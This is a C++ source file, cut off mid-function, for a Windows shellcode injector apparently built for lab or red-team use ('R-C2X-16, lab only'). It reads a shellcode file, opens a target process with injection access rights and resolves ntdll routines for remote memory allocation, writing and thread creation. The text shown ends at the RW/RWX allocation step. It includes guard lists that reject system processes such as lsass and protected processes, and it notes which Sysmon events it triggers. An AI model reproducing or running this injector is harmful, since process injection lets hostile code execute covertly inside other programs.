constexpr SIZE_T kMaxPayload = 16ULL * 1024 * 1024; // D02: 1 B - 16 MiB
constexpr SIZE_T kMaxConfig = 1024 * 1024;          // D02: JSON <= 1 MiB
constexpr size_t kMaxPathChars = 260;

// ---------- 字符串、编码与时间工具 ----------
std::string jsonEscape(const std::string& s) {
    std::string o; for (unsigned char c : s) {
        switch (c) {
            case '"': o += "\\\""; break; case '\\': o += "\\\\"; break;
            case '\b': o += "\\b"; break; case '\f': o += "\\f"; break;
            case '\n': o += "\\n"; break; case '\r': o += "\\r"; break;
            case '\t': o += "\\t"; break;
            default:
                if (c < 0x20) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); o += b; }
                else o += (char)c; // UTF-8 字节原样保留
        }
    }
    return o;
}
// 截断到 <=256 字节且不切断 UTF-8 字符，满足 D02 的 msg 约束。
std::string truncateUtf8(const std::string& s, size_t limit = 256) {
    if (s.size() <= limit) return s; size_t n = limit;
    while (n > 0 && ((unsigned char)s[n] & 0xC0) == 0x80) --n; return s.substr(0, n);
}
bool isValidUtf8(const std::string& s) {
    size_t i = 0; while (i < s.size()) {
        unsigned char c = (unsigned char)s[i]; if (c < 0x80) { ++i; continue; }
        size_t need = 0; uint32_t cp = 0; if ((c & 0xE0) == 0xC0) { need = 1; cp = c & 0x1F; }
        else if ((c & 0xF0) == 0xE0) { need = 2; cp = c & 0x0F; }
        else if ((c & 0xF8) == 0xF0) { need = 3; cp = c & 0x07; }
        else return false; if (i + need >= s.size()) return false;
        for (size_t k = 1; k <= need; ++k) {
            unsigned char d = (unsigned char)s[i + k]; if ((d & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (d & 0x3F);
        }
        if ((need == 1 && cp < 0x80) || (need == 2 && cp < 0x800) ||
            (need == 3 && cp < 0x10000) || cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += need + 1;
    }
    return true;
}
size_t utf8CharCount(const std::string& s) {
    size_t n = 0; for (unsigned char c : s) if ((c & 0xC0) != 0x80) ++n;
    return n;
}
std::wstring utf8ToWide(const std::string& s) {
    if (s.empty()) return L""; int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), (int)s.size(), nullptr, 0);
    if (n <= 0) return L""; std::wstring w((size_t)n, L'\0');
    return (MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), (int)s.size(), &w[0], n) == n)
        ? w : L"";
}
std::string narrowAscii(const std::wstring& path) { // 只取文件名用于护栏名单比对
    size_t pos = path.find_last_of(L"\\/"); std::wstring name = (pos == std::wstring::npos) ? path : path.substr(pos + 1);
    std::string out; for (wchar_t wc : name) out += (wc < 0x80) ? (char)std::tolower((unsigned char)wc) : '?';
    return out;
}
bool parseDecimalU32(const std::string& s, uint32_t& out) {
    if (s.empty()) return false; uint64_t v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false; v = v * 10 + (unsigned)(c - '0');
        if (v > 0xFFFFFFFFULL) return false;
    }
    out = (uint32_t)v; return true;
}
std::string utcNowIso() {
    FILETIME ft{}; GetSystemTimeAsFileTime(&ft); ULARGE_INTEGER u{}; u.LowPart = ft.dwLowDateTime; u.HighPart = ft.dwHighDateTime;
    constexpr uint64_t kEpoch = 116444736000000000ULL; // 1601 -> 1970，单位 100 ns
    long long ms100 = (u.QuadPart > kEpoch) ? (long long)((u.QuadPart - kEpoch) / 10000ULL) : 0;
    time_t sec = (time_t)(ms100 / 1000); struct tm tmv{};
#if defined(_MSC_VER)
    gmtime_s(&tmv, &sec);
#else
    gmtime_r(&sec, &tmv);
#endif
    char b[40]; std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03dZ",
                  tmv.tm_year + 1900, tmv.tm_mon + 1, tmv.tm_mday,
                  tmv.tm_hour, tmv.tm_min, tmv.tm_sec, (int)(ms100 % 1000)); return b;
}
const char* ntstatusName(NTSTATUS s) {
    switch ((uint32_t)s) {
        case 0x00000000U: return "STATUS_SUCCESS";
        case 0xC0000022U: return "STATUS_ACCESS_DENIED";
        case 0xC0000008U: return "STATUS_INVALID_HANDLE";
        case 0xC000000DU: return "STATUS_INVALID_PARAMETER";
        case 0xC0000017U: return "STATUS_NO_MEMORY";
        case 0xC0000018U: return "STATUS_CONFLICTING_ADDRESSES";
        case 0xC0000045U: return "STATUS_INVALID_PAGE_PROTECTION";
        case 0xC000010AU: return "STATUS_PROCESS_IS_TERMINATING";
        case 0x8000000DU: return "STATUS_PARTIAL_COPY";
        case 0xC0000023U: return "STATUS_BUFFER_TOO_SMALL";
        case 0xC00000BBU: return "STATUS_NOT_SUPPORTED";
        default: return "STATUS_UNKNOWN";
    }
}
const char* winErrName(DWORD e) {
    switch (e) {
        case ERROR_FILE_NOT_FOUND: return "ERROR_FILE_NOT_FOUND";
        case ERROR_PATH_NOT_FOUND: return "ERROR_PATH_NOT_FOUND";
        case ERROR_ACCESS_DENIED: return "ERROR_ACCESS_DENIED";
        case ERROR_INVALID_PARAMETER: return "ERROR_INVALID_PARAMETER";
        case ERROR_NOT_ENOUGH_MEMORY: return "ERROR_NOT_ENOUGH_MEMORY";
        case ERROR_INVALID_HANDLE: return "ERROR_INVALID_HANDLE";
        default: return "ERROR_UNKNOWN";
    }
}
// NTSTATUS -> D02 退出码分类（0-4）：拒绝访问 4；参数/校验类 3；其余内核错误 2。
int rcFromNtStatus(NTSTATUS s) {
    if (NtOk(s)) return 0; switch ((uint32_t)s) {
        case 0xC0000022U: return 4;
        case 0xC000000DU: case 0xC0000045U: case 0x8000000DU: case 0xC0000023U: return 3;
        default: return 2;
    }
}
int rcFromWinError(DWORD e) {
    if (e == ERROR_ACCESS_DENIED) return 4;
    if (e == ERROR_INVALID_PARAMETER || e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) return 1;
    return 2;
}
const char* shortCode(int rc) {
    switch (rc) { case 0: return "E_OK"; case 1: return "E_ARG"; case 3: return "E_VERIFY";
                  case 4: return "E_PERM"; default: return "E_INTERNAL"; }
}

// ---------- D02 第 4 节：JSON Lines 日志（stderr） ----------
int levelFromName(const std::string& s) {
    if (s == "DEBUG") return 0; if (s == "INFO") return 1; if (s == "WARN") return 2; if (s == "ERROR") return 3;
    return -1;
}
struct Logger {
    int minLevel = 1; explicit Logger(int lvl = 1) : minLevel(lvl) {}
    void emit(int lvl, const char* event, int rc, const std::string& msg,
              const std::string& err = "", long long bytes = -1) const {
        static const char* kNames[] = {"DEBUG", "INFO", "WARN", "ERROR"}; if (lvl < minLevel) return;
        std::string line = "{\"ts\":\"" + utcNowIso() + "\",\"level\":\"" + std::string(kNames[lvl]) +
            "\",\"component\":\"ntinject\",\"event\":\"" + event +
            "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
            ",\"msg\":\"" + jsonEscape(truncateUtf8(msg)) + "\"";
        if (!err.empty()) line += ",\"err\":\"" + jsonEscape(truncateUtf8(err)) + "\"";
        if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes); line += "}\n";
        std::fputs(line.c_str(), stderr); std::fflush(stderr);
    }
}; int fatal(const Logger& log, int rc, const std::string& msg, const std::string& err = "") {
    log.emit(3, "fatal", rc, msg, err); // 固定 ERROR 级别
    return rc;
}

// ---------- 最小扁平 JSON 对象解析器：严格 UTF-8/BOM/重复键/顶层对象/尾随内容 ----------
// 只接受扁平对象（值可为 string/number/true/false/null，不含嵌套对象/数组与 \u 转义），
// 未知字段忽略只计数，不打印字段名与值；其余语法错误归 E_JSON=3。
class JsonObject {
public:
    std::vector<std::pair<std::string, std::string>> fields; int unknownCount = 0;
    bool get(const std::string& k, std::string& v) const {
        for (const auto& kv : fields) if (kv.first == k) { v = kv.second; return true; }
        return false;
    }
    static bool parse(const std::string& s, JsonObject& out, std::string& err) {
        if (s.empty()) { err = "empty JSON"; return false; }
        if (s.size() >= 3 && (unsigned char)s[0] == 0xEF && (unsigned char)s[1] == 0xBB &&
            (unsigned char)s[2] == 0xBF) { err = "UTF-8 BOM"; return false; }
        if (!isValidUtf8(s) || s.size() > kMaxConfig) { err = "invalid UTF-8 or > 1 MiB"; return false; }
        size_t p = 0; ws(s, p); if (p >= s.size() || s[p] != '{') { err = "top-level not object"; return false; }
        std::vector<std::string> seen; for (++p, ws(s, p); p < s.size() && s[p] != '}'; ws(s, p)) {
            std::string k, v; if (!str(s, p, k, err)) return false;
            ws(s, p); if (p >= s.size() || s[p] != ':') { err = "missing colon"; return false; }
            ++p; ws(s, p); if (!scalar(s, p, v, err)) return false;
            for (const auto& x : seen) if (x == k) { err = "duplicate key"; return false; }
            seen.push_back(k); bool known = (k == "target_pid" || k == "shellcode_file" || k == "log_level");
            if (known) out.fields.emplace_back(k, v); else ++out.unknownCount; ws(s, p);
            if (p >= s.size()) { err = "unterminated object"; return false; }
            if (s[p] == ',') { ++p; ws(s, p); if (p >= s.size() || s[p] == '}') { err = "trailing comma"; return false; }
            } else if (s[p] != '}') { err = "expected comma or brace"; return false; }
        }
        if (p >= s.size() || s[p] != '}') { err = "unterminated object"; return false; }
        ws(s, ++p); if (p != s.size()) { err = "trailing content"; return false; }
        return true;
    }
private:
    static void ws(const std::string& s, size_t& p) {
        while (p < s.size() && (s[p] == ' ' || s[p] == '\t' || s[p] == '\r' || s[p] == '\n')) ++p;
    }
    static bool str(const std::string& s, size_t& p, std::string& o, std::string& err) {
        if (p >= s.size() || s[p] != '"') { err = "expected string"; return false; }
        ++p; o.clear(); while (p < s.size()) {
            unsigned char c = (unsigned char)s[p]; if (c == '"') { ++p; return true; }
            if (c < 0x20) { err = "unescaped control char"; return false; }
            if (c != '\\') { o += s[p++]; continue; }
            if (++p >= s.size()) { err = "unterminated escape"; return false; }
            switch (s[p++]) {
                case '"': o += '"'; break; case '\\': o += '\\'; break; case '/': o += '/'; break;
                case 'b': o += '\b'; break; case 'f': o += '\f'; break; case 'n': o += '\n'; break;
                case 'r': o += '\r'; break; case 't': o += '\t'; break;
                default: err = "unsupported escape"; return false; // 含 \u，按 E_JSON 拒绝
            }
        }
        err = "unterminated string"; return false;
    }
    static bool scalar(const std::string& s, size_t& p, std::string& o, std::string& err) {
        if (p >= s.size()) { err = "missing value"; return false; }
        o.clear(); if (s[p] == '"') return str(s, p, o, err);
        if (s[p] == '-' || (s[p] >= '0' && s[p] <= '9')) {
            size_t b = p; if (s[p] == '-') ++p;
            if (p >= s.size()) { err = "bad number"; return false; }
            if (s[p] == '0') ++p; else if (s[p] >= '1' && s[p] <= '9') while (p < s.size() && s[p] >= '0' && s[p] <= '9') ++p;
            else { err = "bad number"; return false; }
            if (p < s.size() && s[p] == '.') { ++p;
                if (p >= s.size() || s[p] < '0' || s[p] > '9') { err = "bad fraction"; return false; }
                while (p < s.size() && s[p] >= '0' && s[p] <= '9') ++p; }
            if (p < s.size() && (s[p] == 'e' || s[p] == 'E')) { ++p; if (p < s.size() && (s[p] == '+' || s[p] == '-')) ++p;
                if (p >= s.size() || s[p] < '0' || s[p] > '9') { err = "bad exponent"; return false; }
                while (p < s.size() && s[p] >= '0' && s[p] <= '9') ++p; }
            o = s.substr(b, p - b); return true;
        }
        if (s.compare(p, 4, "true") == 0) { p += 4; o = "true"; return true; }
        if (s.compare(p, 5, "false") == 0) { p += 5; o = "false"; return true; }
        if (s.compare(p, 4, "null") == 0) { p += 4; o = "null"; return true; }
        err = "unsupported JSON value (flat object required)"; return false;
    }
};
// ---------- RAII 守卫：异常栈展开时先释放远程页，再关线程/进程句柄 ----------
struct HandleGuard {
    HANDLE h = nullptr; explicit HandleGuard(HANDLE v = nullptr) : h(v) {}
    ~HandleGuard() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); }
    HandleGuard(const HandleGuard&) = delete; HandleGuard& operator=(const HandleGuard&) = delete;
    HANDLE get() const { return h; }
    void reset(HANDLE v = nullptr) {
        if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); h = v;
    }
}; struct RemoteMemGuard {
    HANDLE proc; PVOID base; SIZE_T size; bool armed = true; RemoteMemGuard(HANDLE p, PVOID b, SIZE_T s) : proc(p), base(b), size(s) {}
    ~RemoteMemGuard() { // MEM_RELEASE 时 dwSize 必须为 0，lpAddress 为分配返回的基址
        if (armed && proc && base) VirtualFreeEx(proc, base, 0, MEM_RELEASE);
    }
    RemoteMemGuard(const RemoteMemGuard&) = delete; RemoteMemGuard& operator=(const RemoteMemGuard&) = delete;
    void disarm() { armed = false; }
}; struct Config {
    uint32_t pid = CSKF_TARGET_PID_DEFAULT; std::string shellcodeFile = CSKF_SHELLCODE_FILE_DEFAULT;
    std::string logLevel = CSKF_LOG_LEVEL_DEFAULT; std::string configPath = CSKF_CONFIG_DEFAULT;
    std::string api = "ntcreatethreadex", mode = "rw-then-rx"; bool suspend = false, selftest = false, help = false;
    uint32_t waitMs = 5000;
}; void printHelp() {
    std::fputs(
        "NtCreateThreadEx / RtlCreateUserThread remote thread (R-C2X-16, lab only)\n"
        "  --pid <uint32>|<SHELLCODE_FILE via --shellcode> / --shellcode <path>\n"
        "  --log-level DEBUG|INFO|WARN|ERROR   --config <path>\n"
        "  --api ntcreatethreadex|rtlcreateuserthread   --mode rw-then-rx|rwx\n"
        "  --suspend   --wait-ms <100..600000>   --selftest   --help\n", stdout);
}
int loadJsonFile(const std::string& path, JsonObject& obj, std::string& err) {
    std::wstring wpath = utf8ToWide(path); if (wpath.empty()) { err = "invalid UTF-8 config path"; return 1; }
    HANDLE h = CreateFileW(wpath.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) { err = std::string("config open failed: ") + winErrName(GetLastError()); return 1; }
    HandleGuard hg(h); LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0 || (uint64_t)sz.QuadPart > kMaxConfig) {
        err = "config size invalid or > 1 MiB"; return 1;
    }
    std::string text((size_t)sz.QuadPart, '\0'); DWORD got = 0;
    if (!text.empty() && !ReadFile(h, &text[0], (DWORD)text.size(), &got, nullptr)) {
        err = std::string("config read failed: ") + winErrName(GetLastError()); return 1;
    }
    text.resize(got); return JsonObject::parse(text, obj, err) ? 0 : 1;
}
// 按 D02 第 3 节合并四层配置：命令行 > 环境变量 > JSON 字段 > 编译期默认宏。
int resolveConfig(int argc, char** argv, Config& cfg, Logger& log) {
    std::string cliPid, cliShell, cliLevel, cliConfig; bool hasPid = false, hasShell = false, hasLevel = false, hasConfig = false;
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i]; auto need = [&](const char* name, std::string& dst) -> bool {
            if (i + 1 >= argc) { fatal(log, 1, std::string("missing value for ") + name, "E_ARG"); return false; }
            dst = argv[++i]; return true;
        }; if (a == "--help") { cfg.help = true; return 0; }
        else if (a == "--pid") { if (!need(a.c_str(), cliPid)) return 1; hasPid = true; }
        else if (a == "--shellcode") { if (!need(a.c_str(), cliShell)) return 1; hasShell = true; }
        else if (a == "--log-level") { if (!need(a.c_str(), cliLevel)) return 1; hasLevel = true; }
        else if (a == "--config") { if (!need(a.c_str(), cliConfig)) return 1; hasConfig = true; }
        else if (a == "--api") {
            if (!need(a.c_str(), cfg.api)) return 1;
            if (cfg.api != "ntcreatethreadex" && cfg.api != "rtlcreateuserthread") return fatal(log, 1, "invalid --api", "E_ARG");
        } else if (a == "--mode") {
            if (!need(a.c_str(), cfg.mode)) return 1;
            if (cfg.mode != "rw-then-rx" && cfg.mode != "rwx") return fatal(log, 1, "invalid --mode", "E_ARG");
        } else if (a == "--wait-ms") {
            std::string v; if (!need(a.c_str(), v)) return 1; uint32_t n = 0;
            if (!parseDecimalU32(v, n) || n < 100 || n > 600000) return fatal(log, 1, "invalid --wait-ms", "E_ARG: 100..600000");
            cfg.waitMs = n;
        } else if (a == "--suspend") cfg.suspend = true; else if (a == "--selftest") cfg.selftest = true;
        else return fatal(log, 1, "unknown argument: " + a.substr(0, 64), "E_ARG");
    }
    if (hasLevel && levelFromName(cliLevel) >= 0) log = Logger(levelFromName(cliLevel)); // 命令行级先生效
    std::string envPid, envShell, envLevel, envConfig; if (const char* v = std::getenv("CSKF_TARGET_PID")) if (*v) envPid = v;
    if (const char* v = std::getenv("CSKF_SHELLCODE_FILE")) if (*v) envShell = v;
    if (const char* v = std::getenv("CSKF_LOG_LEVEL")) if (*v) envLevel = v;
    if (const char* v = std::getenv("CSKF_CONFIG")) if (*v) envConfig = v; uint32_t envPidNum = 0;
    if (!envPid.empty() && !parseDecimalU32(envPid, envPidNum)) return fatal(log, 3, "CSKF_TARGET_PID invalid", "E_VERIFY");
    // 配置入口：--config > CSKF_CONFIG > 编译期默认宏。
    bool explicitConfig = hasConfig || !envConfig.empty();
    if (hasConfig) cfg.configPath = cliConfig; else if (!envConfig.empty()) cfg.configPath = envConfig;
    JsonObject json; std::string jerr; int lr = loadJsonFile(cfg.configPath, json, jerr); // 默认路径不存在时跳过文件层
    if (lr != 0) {
        bool missing = (jerr.find("config open failed") == 0);
        if (explicitConfig) return fatal(log, 1, "explicit config unavailable: " + jerr, "E_ARG");
        if (!missing) return fatal(log, 3, "invalid default config: " + jerr, "E_JSON");
    } else if (json.unknownCount > 0)
        log.emit(2, "config.unknown", 0, "ignored unknown JSON fields: " + std::to_string(json.unknownCount));
    // 合并优先级（低->高）：宏默认 <- JSON <- 环境变量 <- 命令行。
    std::string jPid, jShell, jLevel; uint32_t n = 0; if (json.get("target_pid", jPid)) {
        if (!parseDecimalU32(jPid, n)) return fatal(log, 3, "JSON target_pid invalid", "E_VERIFY");
        cfg.pid = n;
    }
    if (json.get("shellcode_file", jShell)) cfg.shellcodeFile = jShell; if (json.get("log_level", jLevel)) cfg.logLevel = jLevel;
    if (!envPid.empty()) cfg.pid = envPidNum; if (!envShell.empty()) cfg.shellcodeFile = envShell;
    if (!envLevel.empty()) cfg.logLevel = envLevel; if (hasPid) {
        if (!parseDecimalU32(cliPid, n)) return fatal(log, 1, "--pid invalid", "E_ARG"); cfg.pid = n;
    }
    if (hasShell) cfg.shellcodeFile = cliShell; if (hasLevel) cfg.logLevel = cliLevel;
    int finalLvl = levelFromName(cfg.logLevel);
    if (finalLvl < 0) return fatal(log, 1, "invalid log level", "E_ARG: DEBUG|INFO|WARN|ERROR");
    log = Logger(finalLvl);
    // 最终校验：路径（UTF-8/<=260 字符/可转 UTF-16）与 PID 护栏。
    if (cfg.shellcodeFile.empty() || !isValidUtf8(cfg.shellcodeFile) ||
        utf8CharCount(cfg.shellcodeFile) > kMaxPathChars || utf8ToWide(cfg.shellcodeFile).empty())
        return fatal(log, 1, "invalid shellcode path", "E_ARG: empty, invalid UTF-8 or >260 chars");
    if (cfg.pid == 0 || cfg.pid == 4 || cfg.pid == GetCurrentProcessId())
        return fatal(log, 1, "target PID rejected by guard", "E_ARG: 0, 4 or current PID");
    log.emit(1, "config.loaded", 0, "config loaded: pid=" + std::to_string(cfg.pid) +
             " api=" + cfg.api + " mode=" + cfg.mode + " wait_ms=" + std::to_string(cfg.waitMs) +
             " suspend=" + (cfg.suspend ? "1" : "0") + " log_level=" + cfg.logLevel +
             " selftest=" + (cfg.selftest ? "1" : "0")); return 0;
}
int loadPayload(const Config& cfg, const Logger& log, std::vector<uint8_t>& buf) {
    HANDLE h = CreateFileW(utf8ToWide(cfg.shellcodeFile).c_str(), GENERIC_READ, FILE_SHARE_READ,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr); if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError(); int rc = rcFromWinError(e);
        log.emit(3, "payload.load", rc, "open shellcode file failed",
                 std::string(rc == 1 ? "E_NOT_FOUND: " : "E_INTERNAL: ") + winErrName(e)); return rc;
    }
    HandleGuard hg(h); LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart <= 0 || (uint64_t)sz.QuadPart > kMaxPayload) {
        log.emit(3, "payload.load", 3, "shellcode size out of range (1 B - 16 MiB)", "E_VERIFY");
        return 3;
    }
    size_t want = (size_t)sz.QuadPart; buf.resize(want);
    size_t total = 0; while (total < want) {
        DWORD got = 0; if (!ReadFile(h, buf.data() + total, (DWORD)(want - total), &got, nullptr)) {
            DWORD e = GetLastError(); int rc = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
            log.emit(3, "payload.load", rc, "read shellcode failed",
                     std::string("E_INTERNAL: ") + winErrName(e)); return rc;
        }
        if (got == 0) break; // 文件被并发截断
        total += got;
    }
    if (total != want) {
        buf.clear(); log.emit(3, "payload.load", 2, "short read of shellcode file", "E_INTERNAL");
        return 2;
    }
    log.emit(1, "payload.loaded", 0, "shellcode loaded: " + std::to_string(total) + " bytes", "", (long long)total);
    return 0;
}
struct NativeApis {
    PfnAllocEx allocEx = nullptr; PfnWriteVm writeVm = nullptr; PfnProtectVm protectVm = nullptr;
    PfnCreateThreadEx createThreadEx = nullptr; PfnRtlCreateUserThread rtlCreateUserThread = nullptr;
    PfnResumeThread resumeThread = nullptr; PfnTerminateThread terminateThread = nullptr;
    PfnQueryInfoProcess queryInfoProcess = nullptr;
}; template <typename T>
bool resolveExport(HMODULE ntdll, const char* name, T& fn, const Logger& log, bool required) {
    void* p = reinterpret_cast<void*>(GetProcAddress(ntdll, name)); if (!p) {
        if (required) log.emit(3, "api.fail", 3, std::string("missing ntdll export: ") + name,
                               "E_VERIFY: unsupported Windows version or export stripped"); return false;
    }
    fn = reinterpret_cast<T>(p); char b[32]; std::snprintf(b, sizeof(b), "0x%p", p);
    log.emit(1, "api.resolved", 0, std::string("ntdll export resolved: ") + name + "=" + b); return true;
}
int resolveApis(NativeApis& api, const Config& cfg, const Logger& log) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll"); // 不增加引用计数，禁止 FreeLibrary
    if (!ntdll) return fatal(log, 3, "cannot get ntdll.dll handle", "E_VERIFY"); bool ok = true;
    ok &= resolveExport(ntdll, "NtAllocateVirtualMemoryEx", api.allocEx, log, true);
    ok &= resolveExport(ntdll, "NtWriteVirtualMemory", api.writeVm, log, true);
    ok &= resolveExport(ntdll, "NtQueryInformationProcess", api.queryInfoProcess, log, true); if (cfg.mode == "rw-then-rx")
        ok &= resolveExport(ntdll, "NtProtectVirtualMemory", api.protectVm, log, true); if (cfg.api == "ntcreatethreadex")
        ok &= resolveExport(ntdll, "NtCreateThreadEx", api.createThreadEx, log, true); else
        ok &= resolveExport(ntdll, "RtlCreateUserThread", api.rtlCreateUserThread, log, true); if (cfg.suspend) {
        ok &= resolveExport(ntdll, "NtResumeThread", api.resumeThread, log, true);
        resolveExport(ntdll, "NtTerminateThread", api.terminateThread, log, false);
    }
    return ok ? 0 : 3;
}
bool isBlockedSystemImage(const std::string& lowerName) {
    static const char* kBlocked[] = {
        "system", "registry", "memcompression", "smss.exe", "csrss.exe",
        "wininit.exe", "services.exe", "lsass.exe", "winlogon.exe",
        "svchost.exe", "lsaiso.exe", "dwm.exe"
    }; for (const char* b : kBlocked) if (lowerName == b) return true;
    return false;
}
std::wstring queryImagePath(HANDLE h) {
    std::vector<wchar_t> buf(1024, L'\0'); DWORD n = (DWORD)buf.size(); // QUERY_INFORMATION 或 QUERY_LIMITED_INFORMATION
    if (!QueryFullProcessImageNameW(h, 0, buf.data(), &n)) return L""; return std::wstring(buf.data(), n);
}
// 打开目标并检查护栏与架构；成功时通过 outProc 交出句柄。
// 护栏：读映像名拒绝系统关键进程，读 PS_PROTECTION 拒绝 PPL，再校验架构。
int openAndGuard(const Config& cfg, const NativeApis& api, const Logger& log, HandleGuard& outProc) {
    constexpr DWORD kAccess = PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
                              PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_VM_WRITE; // 0x43A
    HANDLE h = OpenProcess(kAccess, FALSE, cfg.pid); if (!h) {
        DWORD e = GetLastError(); int rc = (e == ERROR_ACCESS_DENIED) ? 4 : (e == ERROR_INVALID_PARAMETER ? 1 : 2);
        std::string why = winErrName(e);
        // 权限被拒时 retry 一次 QUERY_LIMITED_INFORMATION 仅读映像名/保护级别以细化原因；
        // 多一次 OpenProcess 会多产生一条 Sysmon 10（ProcessAccess）。
        HandleGuard limited(OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, cfg.pid)); if (limited.get()) {
            std::string name = narrowAscii(queryImagePath(limited.get()));
            if (isBlockedSystemImage(name)) why += "; blocked system image " + name; else {
                CskfPsProtection prot{}; ULONG retLen = 0; char b[16];
                NTSTATUS qst = api.queryInfoProcess(limited.get(), kProtectInfo, &prot, sizeof(prot), &retLen);
                std::snprintf(b, sizeof(b), "level=0x%02X", prot.Level);
                if (NtOk(qst) && retLen >= 1 && (prot.Level & 0x07) != 0) why += "; protected/PPL target " + b;
            }
        }
        log.emit(3, "openprocess.fail", rc, "cannot open target process", std::string(shortCode(rc)) + ": " + why);
        return rc;
    }
    outProc.reset(h); char mask[16], pb[16]; std::snprintf(mask, sizeof(mask), "0x%X", kAccess);
    log.emit(1, "openprocess.ok", 0, "process opened: pid=" + std::to_string(cfg.pid) + " access=" + mask);
    std::string name = narrowAscii(queryImagePath(h)); if (isBlockedSystemImage(name)) {
        log.emit(3, "target.reject", 1, "blocked system image: " + name, "E_ARG: system critical process");
        return 1;
    }
    log.emit(1, "target.info", 0, "target image: " + name);
    // ProcessProtectionInformation=0x3D，Type != 0 即 Protected/ProtectedLight（PPL）。
    CskfPsProtection prot{}; ULONG retLen = 0; NTSTATUS qst = api.queryInfoProcess(h, kProtectInfo, &prot, sizeof(prot), &retLen);
    std::snprintf(pb, sizeof(pb), "0x%02X", prot.Level); if (NtOk(qst) && retLen >= 1) {
        if ((prot.Level & 0x07) != 0) {
            log.emit(3, "protection.reject", 1, std::string("protected/PPL target: level=") + pb, "E_ARG: protected process guard");
            return 1;
        }
        log.emit(1, "protection.ok", 0, std::string("target not protected: level=") + pb);
    } else if (!NtOk(qst)) {
        log.emit(2, "protection.ok", 0, "protection query not available", std::string("WARN: ") + ntstatusName(qst));
    }
    // IsWow64Process2 有效机器类型：processMachine=UNKNOWN 时取 nativeMachine。
    USHORT sp = 0, sn = 0, tp = 0, tn = 0; if (!IsWow64Process2(GetCurrentProcess(), &sp, &sn) || !IsWow64Process2(h, &tp, &tn)) {
        int rc = (GetLastError() == ERROR_ACCESS_DENIED) ? 4 : 2;
        log.emit(3, "arch.fail", rc, "IsWow64Process2 failed", std::string(winErrName(GetLastError())));
        return rc;
    }
    USHORT se = (sp == IMAGE_FILE_MACHINE_UNKNOWN) ? sn : sp; USHORT te = (tp == IMAGE_FILE_MACHINE_UNKNOWN) ? tn : tp;
    char ab[64]; std::snprintf(ab, sizeof(ab), "injector=0x%04X target=0x%04X", se, te);
    if (se != IMAGE_FILE_MACHINE_AMD64 || te != IMAGE_FILE_MACHINE_AMD64 || sizeof(void*) != 8) {
        log.emit(3, "arch.fail", 3, std::string("architecture mismatch: ") + ab, "E_VERIFY: requires AMD64");
        return 3;
    }
    log.emit(1, "arch.ok", 0, std::string("architecture match via IsWow64Process2: ") + ab); return 0;
}
// 返回 0 表示线程已终止、可安全释放远程页；非 0 表示跳过释放并返回退出码。
int waitAndInterpret(HANDLE hThread, const Config& cfg, const Logger& log, RemoteMemGuard& rm) {
    DWORD wr = WaitForSingleObject(hThread, cfg.waitMs), code = 0; if (wr == WAIT_OBJECT_0) {
        if (!GetExitCodeThread(hThread, &code))
            log.emit(2, "thread.probe", 2, "GetExitCodeThread failed after wait", std::string("WARN: ") + winErrName(GetLastError()));
        else {
            char b[16]; std::snprintf(b, sizeof(b), "0x%X", code);
            log.emit(code == 0 ? 1 : 2, "thread.exited", 0, std::string("remote thread exited: code=") + b);
        }
        return 0;
    }
    // 超时或等待失败：STILL_ACTIVE=259 有歧义，按保守处理，不释放正在执行的页。
    bool got = GetExitCodeThread(hThread, &code); bool running = !got || code == STILL_ACTIVE;
    if (wr == WAIT_TIMEOUT)
        log.emit(2, "thread.wait", running ? 2 : 0,
                 running ? "wait timed out: thread may still be running" : "wait timed out but thread already exited",
                 running ? "E_TIMEOUT" : ""); else
        log.emit(3, "thread.wait", 2, "WaitForSingleObject failed", std::string("E_INTERNAL: ") + winErrName(GetLastError()));
    if (running) {
        rm.disarm(); log.emit(3, "cleanup.skip", 2, "remote allocation kept to avoid crashing running thread",
                 wr == WAIT_TIMEOUT ? "E_TIMEOUT" : "E_INTERNAL"); return 2;
    }
    char b[16]; std::snprintf(b, sizeof(b), "0x%X", code);
    log.emit(1, "thread.exited", 0, std::string("remote thread exited after wait race: code=") + b);
    return wr == WAIT_TIMEOUT ? 0 : 2; // 超时边界竞态且已结束按成功清理；等待 API 失败归 2
}
int runInjection(const Config& cfg, NativeApis& api, const Logger& log, std::vector<uint8_t>& payload) {
    HandleGuard proc; int rc = openAndGuard(cfg, api, log, proc);
    if (rc != 0) return rc;
    // 1) NtAllocateVirtualMemoryEx：BaseAddress 与 RegionSize 均为 in/out 指针；
    //    nullptr, 0 扩展参数表示普通私有保留/提交分配，页大小按系统取整写回 regionSize。
    PVOID base = nullptr; SIZE_T regionSize = payload.size();
    ULONG initProt = (cfg.mode == "rwx") ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE;
    NTSTATUS st = api.allocEx(proc.get(), &base, &regionSize,
                              MEM_COMMIT | MEM_RESERVE, initProt, nullptr, 0);
    char sb[20], ab[32]; std::snprintf(sb, sizeof(sb), "0x%08X", (uint32_t)st); if (!NtOk(st) || !base) {
